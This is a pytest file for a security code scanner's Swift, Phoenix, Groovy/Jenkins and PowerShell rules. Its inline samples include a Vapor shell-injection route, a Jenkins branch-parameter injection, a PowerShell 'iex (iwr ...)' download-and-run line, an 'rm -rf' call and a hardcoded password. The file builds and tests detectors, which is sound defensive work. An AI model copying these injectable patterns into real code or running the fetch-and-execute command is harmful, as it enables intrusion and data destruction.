"""Tests for the code pattern scan's Swift, Phoenix template, Groovy and PowerShell readers: each
line rule catches its samples and nothing else (a Phoenix assign followed from its controller or
LiveView), the files are read and handed to the right tools, an iOS app's Swift is left to the
mobile check, a pipeline's finding has no path while a Vapor one rises to critical, and the
prefilter's words cover the Swift Opengrep rules (which run with the real binary on the server).
Uses: worker.jobs.code_patterns, tests.test_opengrep_prefilter, core.findings. Used by: pytest.
"""

import re
from pathlib import Path

import pytest

from core.findings import Severity
from tests import test_opengrep_prefilter as prefilter_tests
from worker.jobs import code_patterns as cp
from worker.jobs.code_patterns import files, own, prefilter, tools

SAMPLES = Path(__file__).parent / "fixtures" / "code_patterns" / "own"
FOLDERS = ("swift", "groovy", "powershell", "elixir")
EXPECT = re.compile(r"expect: ([\w-]+)")
REPO, SHA = "me/shop", "abc123def4567890"


def _files() -> list[str]:
    return sorted(
        p.relative_to(SAMPLES).as_posix()
        for folder in FOLDERS
        for p in (SAMPLES / folder).rglob("*")
        if p.is_file()
    )


def test_each_rule_catches_its_samples_and_nothing_else() -> None:
    names = _files()
    want = {
        (rule, rel, n)
        for rel in names
        for n, line in enumerate((SAMPLES / rel).read_text(encoding="utf-8").splitlines(), 1)
        for rule in EXPECT.findall(line)
    }
    res = tools.run_own(SAMPLES, names)
    got = {(h.rule, h.file, h.line) for h in res.hits}
    assert not res.unread
    assert got - want == set(), "flagged but not expected"
    assert want - got == set(), "expected but not flagged"


def test_a_phoenix_assign_is_followed_from_its_controller_and_its_liveview() -> None:
    res = tools.run_own(SAMPLES, _files())
    flows = {
        h.file.rsplit("/", 1)[-1]: [s[1] for s in h.flow.steps]
        for h in res.hits
        if h.rule == "own-ex-xss" and h.flow
    }
    app = "elixir/xss_vulnerable_app"
    assert flows["show.html.heex"][0] == f"{app}/controllers/page_controller.ex"
    assert flows["search_live.html.heex"][0] == f"{app}/live/search_live.ex"
    assert set(flows["xss_vulnerable.html.eex"]) == {"elixir/xss_vulnerable.html.eex"}


def test_the_languages_are_read_and_go_to_their_tools(tmp_path: Path) -> None:
    for rel in (
        "Sources/App/routes.swift",
        "grails-app/controllers/shop/HomeController.groovy",
        "Jenkinsfile",
        "ci/release.jenkinsfile",
        "scripts/deploy.ps1",
        "Modules/Shop/Shop.psm1",
        "lib/shop_web/controllers/page_html/home.html.heex",
        "lib/shop_web/templates/page/index.html.eex",
        "lib/shop_web/live/search_live.html.leex",
        "priv/templates/phx.gen.html/controller.ex.eex",  # a code generator's template
    ):
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text("x\n", encoding="utf-8")
    got = tools.collect(tmp_path, [], [])
    assert got.files["swift"] == ["Sources/App/routes.swift"]
    assert len(got.files["groovy"]) == 3 and len(got.files["powershell"]) == 2
    assert len(got.views) == 3 and got.uncovered == {}
    assert files.OTHER_LANGS == {}
    assert "swift" in cp.TOOL_LANGS["opengrep"]
    assert {"swift", "groovy", "powershell"} <= set(cp.TOOL_LANGS["sfrules"])
    assert {"swift", "groovy", "powershell"} <= set(cp.LANG_NAMES)
    assert own.language_of("Jenkinsfile") == "groovy"
    assert own.language_of("lib/shop_web/live/search_live.html.leex") == "eex"


def test_an_ios_apps_swift_is_left_to_the_mobile_check() -> None:
    app = (
        "import UIKit\nimport CryptoKit\n\nfunc store(password: String) {\n"
        "    let d = Insecure.MD5.hash(data: Data(password.utf8))\n    save(d)\n}\n"
    )
    assert own.check_text("App/Login.swift", app) == []
    assert [f.rule for f in own.check_text("Sources/App/Login.swift", "import Vapor\n" + app)] == [
        "own-swift-pwhash"
    ]
    # Its request-free files never reach Opengrep: a URLRequest is not a request to the app.
    ios = "import UIKit\nlet u = request.url!\nlet t = session.dataTask(with: u)\n"
    assert not prefilter.has_source(ios, "swift")


def test_request_data_into_a_vapor_shell_is_critical_and_a_pipeline_step_is_not(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(cp, "run_opengrep", lambda *a, **k: tools.RunOut())
    (tmp_path / "Sources" / "App").mkdir(parents=True)
    (tmp_path / "Sources" / "App" / "routes.swift").write_text(
        'import Vapor\n\nfunc routes(_ app: Application) throws {\n    app.get("ping") { req -> '
        'String in\n        let host = req.query["host"] ?? ""\n        let task = Process()\n'
        '        task.executableURL = URL(fileURLWithPath: "/bin/sh")\n'
        '        task.arguments = ["-c", "ping -c 1 \\(host)"]\n        try task.run()\n'
        '        return "ok"\n    }\n}\n',
        encoding="utf-8",
    )
    (tmp_path / "Jenkinsfile").write_text(
        "pipeline {\n  agent any\n  stages {\n    stage('x') {\n      steps {\n"
        '        sh "git checkout ${params.BRANCH}"\n      }\n    }\n  }\n}\n',
        encoding="utf-8",
    )
    out = cp.scan(tmp_path, REPO, SHA, [], [], tmp_path)
    by_file = {f.evidence["file"]: f for f in out.findings}
    swift = by_file["Sources/App/routes.swift"]
    assert swift.check_id == "code.pattern.shell" and swift.severity == Severity.critical
    pipeline = by_file["Jenkinsfile"]
    assert pipeline.severity == Severity.medium and not pipeline.evidence.get("flows")


@pytest.mark.parametrize(
    ("rel", "text"),
    [
        ("tests/Deploy.Tests.ps1", "iex (iwr https://get.example.com/i.ps1)\n"),
        ("src/test/groovy/shop/HomeSpec.groovy", 'def dbPassword = "Wint3r-Sh0p-2026"\n'),
        ("Tests/AppTests/RoutesTests.swift", 'import Vapor\nsystem("rm -rf \\(dir)")\n'),
    ],
)
def test_tests_are_left_alone(rel: str, text: str) -> None:
    assert own.check_text(rel, text) == []


def test_strings_and_comments_hold_no_code() -> None:
    quiet = {
        "deploy.ps1": "# iex (iwr https://x.example/i.ps1)\n$m = 'iex (iwr https://x)'\n",
        "build.groovy": "// sh \"git checkout ${params.BRANCH}\"\ndef m = 'Eval.me(params.x)'\n",
    }
    for rel, text in quiet.items():
        assert own.check_text(rel, text) == [], rel


def test_the_prefilter_words_cover_the_swift_rules() -> None:
    prefilter_tests.test_every_rule_has_its_sink_words()
    prefilter_tests.test_every_sink_pattern_is_covered_by_a_word()
    prefilter_tests.test_every_source_is_covered_by_a_word()
    folder = SAMPLES.parent / "opengrep" / "swift"
    for path in folder.glob("*_vulnerable*"):
        assert prefilter.may_match(path.read_text(encoding="utf-8"), "swift"), path.name
